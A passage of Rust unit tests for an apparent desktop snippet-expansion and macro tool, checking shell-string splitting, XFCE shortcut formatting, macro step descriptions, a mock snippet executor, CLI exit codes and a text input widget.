        sst.template_edit.set_text("Today: {iso_date}");
        let built_s = sst.build_validated().unwrap();
        assert_eq!(built_s.trigger, ";dt");
        let _ = i18n::set_active_locale(prev_locale);
    }

    #[test]
    fn test_shlex_and_scope_formatting() {
        assert_eq!(
            model::shlex_split("echo 'hello world' \"foo\\nbar\" baz").unwrap(),
            vec!["echo", "hello world", "foo\\nbar", "baz"]
        );
        assert!(model::shlex_split("echo 'unterminated").is_err());
        assert!(model::shlex_split("echo trailing\\").is_err());
        assert_eq!(
            model::to_xfce_accel("Ctrl+Alt+M").unwrap(),
            "<Primary><Alt>m"
        );
        assert_eq!(
            model::format_scope(&model::Scope::default()),
            "Global"
        );
        assert_eq!(
            model::format_scope(&model::Scope {
                mode: "exclude".into(),
                wm_class: vec!["steam_app_*".into()],
                title: vec![],
            }),
            "Except: steam_app_*"
        );
    }

    #[test]
    fn test_step_descriptions_and_snippet_executor() {
        let steps = [
            MacroStep::Paste { text: "hello\nworld".into() },
            MacroStep::Key { combo: "Ctrl+Enter".into() },
            MacroStep::Delay { ms: 150 },
            MacroStep::FocusOrLaunch {
                wm_class: "notes".into(),
                title: "*Notes*".into(),
                command: "nfua-notepad".into(),
            },
            MacroStep::Run {
                command: "date +%F".into(),
                to_clipboard: true,
                timeout_s: 5.0,
            },
        ];
        assert_eq!(model::describe_step(&steps[0]), "PASTE  'hello\\nworld'");
        assert_eq!(model::describe_step(&steps[1]), "KEY    Ctrl+Enter");
        assert_eq!(model::describe_step(&steps[2]), "DELAY  150 ms");
        assert_eq!(
            model::describe_step(&steps[3]),
            "FOCUS  class=notes, title=*Notes*, cmd=nfua-notepad"
        );
        assert_eq!(
            model::describe_step(&steps[4]),
            "RUN    date +%F -> clipboard"
        );

        let mut snip = model::normalize_snippet_value(&json!({
            "id": "s_exec",
            "kind": "snippet",
            "name": "Rot",
            "trigger": ";r",
            "send_mode": "type",
            "expansion_mode": "rotate",
            "phrases": ["One", "Two"],
        }))
        .unwrap();
        let mut ex = MacroExecutor::new(
            MockBackend {
                events: Vec::new(),
                clip: String::new(),
            },
            true,
        );
        let out = ex.execute_snippet(&mut snip, " ", None);
        assert_eq!(out, "One ");
        assert_eq!(snip.rotate_index, 1);
        assert!(ex.backend.events.contains(&"bs:3".to_string()));
        assert!(ex.backend.events.contains(&"type:One ".to_string()));
    }

    #[test]
    fn test_cli_flags_offline_contract() {
        assert_eq!(run_cli(&["--help".into()]), cli::OK);
        assert_eq!(run_cli(&["--version".into()]), cli::OK);
        assert_eq!(run_cli(&["--keys".into()]), cli::OK);
        assert_eq!(run_cli(&["--keys".into(), "--json".into()]), cli::OK);
        assert_eq!(run_cli(&["--unknown-flag".into()]), cli::USAGE);
        assert_eq!(run_cli(&["--plan".into()]), cli::USAGE);
        assert_eq!(run_cli(&["--export".into()]), cli::USAGE);
        assert_eq!(run_cli(&["--import".into()]), cli::USAGE);
    }

    #[test]
    fn test_widgets_text_input_editing() {
        let mut inp = widgets::TextInput::single("placeholder", false);
        inp.insert_str("hello world");
        assert_eq!(inp.text, "hello world");
        inp.anchor = 6;
        inp.cursor = 11;
        assert_eq!(inp.selected_text(), "world");
        inp.insert_str("nfua");
        assert_eq!(inp.text, "hello nfua");
    }
}
